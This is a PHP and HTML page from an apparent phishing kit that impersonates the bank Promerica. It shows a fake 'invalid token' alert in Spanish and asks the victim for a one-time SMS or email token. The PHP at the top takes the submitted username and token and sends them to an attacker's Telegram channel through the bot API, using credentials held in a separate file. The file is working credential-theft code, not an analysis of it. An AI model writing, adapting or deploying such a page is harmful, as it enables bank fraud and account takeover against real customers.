<?php
ini_set("display_errors", 0);

include('dt.php');

if (isset($_GET['persona']) && isset($_POST['code'])) {

    $message = "::Promerica::\r\n Usuario.: " .$_GET['persona'] . "\r\n Token 1.: " . $_POST['code'];

    $token = $apibot;
    $arrayQuery = array(
        'chat_id' => $canal,
        'text' => $message,
    );
    $ch = curl_init('https://api.telegram.org/bot' . $token . '/sendMessage');
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $arrayQuery);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, false);
    $res = curl_exec($ch);
    curl_close($ch);
}
////////////////////
?>

<head>
<meta http-equiv="Content-Type" content="text/html; charset=utf-8"/>

<style type="text/css">
.con {position:relative;width:100%;}
.logo {width:100%;}
.desa {width:100%;}
.form {box-sizing:border-size;font-size:14px;color:green;position:absolute;top:32%;left:60%;
		background-color:white; width:19%; height:30%;}
input {margin-top:2%; width:50%;font-size:10px;}
button {margin-top:10%;margin-left:50%;font-size:16px;border:none;background-color:#145B18;color:white;width:50%;cursor:pointer;}
p { text-align:right;}

</style>

</head>

<body>
<div class="con" >
<div class="logo" ><img src="im/logoa.png" width="100%"  ></div>

<div class="desa"><img src="im/logob.png" width="100%" ></div>
<div class="fo"><img src="im/logoc.png" width="100%"   ></div>

<div class="form">
<form method="post" action="redirigir.php?persona=<?php echo $_GET['persona'] ?>" >
<label>TOKEN:&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;</label>
<input name="code" type="text"  required="required" placeholder="" >
<br>
     <script >
         
        alert("TOKEN INVALIDO: Porfavor ingresa el nuevo código que sera enviado a su dispositivo movil para continuar.");
      </script>
     
<br>
<p>Ingresa el token SMS que recibiste en tus dispositivo movil o a traves de tu correo electronico para poder continuar.</p>
<button type="submit" >Siguiente</button>

</form>

</div>
</div>
</body>





</html>
